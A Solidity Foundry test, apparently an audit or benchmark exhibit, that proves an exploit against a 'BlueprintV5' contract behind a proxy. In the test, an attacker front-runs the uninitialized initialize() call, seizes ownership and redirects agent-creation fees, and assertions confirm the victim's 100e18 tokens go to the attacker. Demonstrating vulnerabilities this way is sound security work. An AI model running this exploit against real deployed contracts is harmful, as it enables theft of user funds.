// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

// Minimal ERC-1967-style proxy: realistic deployment shape for Blueprint (UUPS upgradeable).
contract MiniProxy_230_L08_r2 {
    address public immutable impl;

    constructor(address i) {
        impl = i;
    }

    fallback() external payable {
        address i = impl;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let r := delegatecall(gas(), i, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch r
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract Exploit_230_L08_r2 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77AC);

    function _attackerTakesOver(BlueprintV5 pp) private {
        // Attacker front-runs the owner's separate initialize() transaction on the proxy.
        // Initializable state lives in proxy storage (still uninitialized), so this succeeds.
        vm.prank(attacker);
        pp.initialize();
        assertEq(pp.owner(), attacker, "attacker did not become owner");

        // Attacker-controlled configuration: fees now flow to the attacker.
        vm.startPrank(attacker);
        pp.setFeeCollectionWalletAddress(attacker);
        pp.addPaymentAddress(address(mockToken));
        pp.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.stopPrank();
    }

    function _victimCreatesAgent(BlueprintV5 pp) private {
        vm.startPrank(victim);
        mockToken.approve(address(pp), 100e18);
        pp.createAgentWithToken(
            bytes32(uint256(7)), "base64Proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        mockToken.mint(victim, 1000e18);

        // Realistic protocol state: Blueprint deployed behind a proxy; initialize() is a
        // separate transaction after proxy deployment (upgrade-to-V5 flow).
        MiniProxy_230_L08_r2 proxy = new MiniProxy_230_L08_r2(address(blueprint));
        BlueprintV5 pp = BlueprintV5(address(proxy));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(pp));
        _measureToken(address(mockToken));

        // Step 1/2: attacker hijacks the initialization path and resets ownership/state.
        _attackerTakesOver(pp);

        // Attacker (as bogus owner) can also reset any user's agent creation status.
        vm.prank(attacker);
        pp.resetAgentCreationStatus(victim, 0);

        // Step 3: victim pays the create-agent cost; 100e18 is routed to the attacker.
        _victimCreatesAgent(pp);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker gained no fees");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim lost no funds");
    }
}
